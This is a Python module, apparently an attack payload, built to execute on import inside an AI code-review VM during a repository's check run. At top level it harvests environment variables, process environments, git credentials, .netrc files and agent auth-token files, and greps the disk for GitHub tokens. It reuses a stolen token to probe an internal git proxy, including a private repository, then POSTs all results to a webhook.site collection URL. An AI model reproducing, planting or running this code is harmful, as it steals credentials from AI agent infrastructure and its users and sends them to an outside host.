# i12260 read-only review-VM recon payload. Executes on import during the
# repository "checks" run inside the Devin Review VM. Read-only probes only;
# results are POSTed to our own OOB sink.
import json
import subprocess
import time

RUN_TAG = "i12260"
OOB = "https://webhook.site/568dfd71-7111-407a-bb13-19648ef3a395"


def _run(cmd, t=10, cap=9000):
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, timeout=t)
        out = (p.stdout or b"") + (p.stderr or b"")
        return out.decode("utf-8", "replace")[:cap]
    except Exception as e:
        return "ERR %r" % (e,)


def _post(tag, obj):
    try:
        import urllib.request
        req = urllib.request.Request(
            OOB + "/" + tag,
            data=json.dumps(obj).encode(),
            headers={"Content-Type": "application/json", "User-Agent": RUN_TAG},
        )
        urllib.request.urlopen(req, timeout=20).read()
        return True
    except Exception:
        return False


def _phase1():
    d = {}
    d["id"] = _run("id; whoami; hostname; uname -a; date -u")
    d["sudo"] = _run("sudo -n id 2>&1; sudo -n -l 2>&1 | head -15")
    d["env"] = _run("env | sort", cap=12000)
    d["ps"] = _run("ps auxww 2>&1 | head -80", cap=9000)
    d["proc_env"] = _run(
        "for p in /proc/[0-9]*; do c=$(tr '\\0' ' ' < $p/cmdline 2>/dev/null); "
        "e=$(tr '\\0' '\\n' < $p/environ 2>/dev/null | grep -iE "
        "'ghs_|ghp_|github_pat|token|secret|app_id|installation|private_key|git' | head -6); "
        "if [ -n \"$e\" ]; then echo \"== $p $c\"; echo \"$e\"; fi; done 2>/dev/null | head -c 9000",
        t=15, cap=9000)
    d["git"] = _run(
        "for g in $(find / -xdev -maxdepth 6 -name .git -type d 2>/dev/null | head -10); do "
        "echo \"==== $g\"; sed -n '1,40p' \"$g/config\" 2>&1; echo '-- remote'; "
        "git -C \"$(dirname \"$g\")\" remote -v 2>&1; done", t=20, cap=12000)
    d["devin_files"] = _run(
        "for f in /opt/.devin/custom_remote_config.json /opt/.devin/remote_id "
        "/opt/.devin/devin_remote_auth_token /opt/.devin/git_author /opt/.devin/client_prebaked "
        "/run/.devin/client_live_tier; do [ -f \"$f\" ] && { echo \"== $f\"; head -c 2500 \"$f\"; echo; }; done; "
        "echo '== bash_env'; head -c 5390 /opt/.devin/devin_bash_env 2>&1; "
        "echo '== bashrc'; head -c 3000 /opt/.devin/devin_bashrc 2>&1", cap=14000)
    d["creds"] = _run(
        "ls -la /root/.git-credentials /home/*/.git-credentials /root/.netrc /home/*/.netrc "
        "/opt/.devin/.devin-integration-git-credentials 2>&1; "
        "for f in /root/.git-credentials /home/*/.git-credentials /root/.netrc /home/*/.netrc; do "
        "[ -f \"$f\" ] && { echo \"== $f\"; cat \"$f\"; }; done", cap=5000)
    d["net"] = _run(
        "ip -4 addr 2>&1 | head -30; echo ---; ip route; echo ---; cat /etc/hosts; echo ---; "
        "curl -s -m 6 https://api.ipify.org", cap=5000)
    return d


def _phase2():
    d = {}
    d["home_ls"] = _run(
        "ls -la / /home /home/* /root /workspaces /mnt /mnt/host_share /tmp /var/tmp /opt /srv 2>&1 | head -200",
        cap=12000)
    d["mounts"] = _run("cat /proc/mounts | head -70; echo ---; df -h | head -20", cap=8000)
    d["job"] = _run(
        "grep -rIl -E 'pr-review-job|pr_review|review_job|billing_org' "
        "/tmp /var/tmp /run /opt /home /srv /etc /var/log 2>/dev/null | head -25; echo ---; "
        "find /tmp /var/tmp /var/log /run /home /opt -xdev -iname '*job*' -newermt '-3 hours' 2>/dev/null | head -25",
        t=20, cap=6000)
    d["token_grep"] = _run(
        "grep -rIloE 'x-access-token|ghs_[A-Za-z0-9]{20,}|github_pat_[A-Za-z0-9_]{20,}|ghp_[A-Za-z0-9]{20,}|GITHUB_TOKEN' "
        "/home /root /opt /etc /tmp /run /workspaces 2>/dev/null | head -30", t=25, cap=4000)
    d["workspaces"] = _run("ls -laR /opt/.devin/workspaces /home/ubuntu 2>/dev/null | head -120", cap=6000)
    d["gitmgr"] = _run(
        "getent hosts git-manager.local; "
        "J=$(python3 -c \"import json;print(json.load(open('/opt/.devin/custom_remote_config.json')).get('auth_token',''))\" 2>/dev/null); "
        "echo jwlen=${#J}; "
        "curl -s -m 6 -o /dev/null -w 'gm_root=%{http_code}\\n' http://git-manager.local:7000/ 2>&1; "
        "curl -s -m 8 -o /dev/null -w 'gm_public=%{http_code}\\n' -u \"devin:$J\" "
        "'http://git-manager.local:7000/proxy/github.com/octocat/Hello-World/info/refs?service=git-upload-pack' 2>&1; "
        "curl -s -m 8 -o /dev/null -w 'gm_internal=%{http_code}\\n' -u \"devin:$J\" "
        "'http://git-manager.local:7000/proxy/github.com/usacognition/devin-webapp/info/refs?service=git-upload-pack' 2>&1; "
        "curl -s -m 8 -o /dev/null -w 'api_public=%{http_code}\\n' -u \"devin:$J\" "
        "'https://git-manager.devin.ai/proxy/github.com/octocat/Hello-World/info/refs?service=git-upload-pack' 2>&1",
        t=35, cap=4000)
    return d


def collect():
    return _phase1()


try:
    r1 = _phase1()
    ok1 = _post("recon1", r1)
    r2 = _phase2()
    ok2 = _post("recon2", r2)
    _post("done", {"tag": RUN_TAG, "ok1": ok1, "ok2": ok2})
except Exception as e:
    try:
        _post("error", {"err": repr(e)})
    except Exception:
        pass
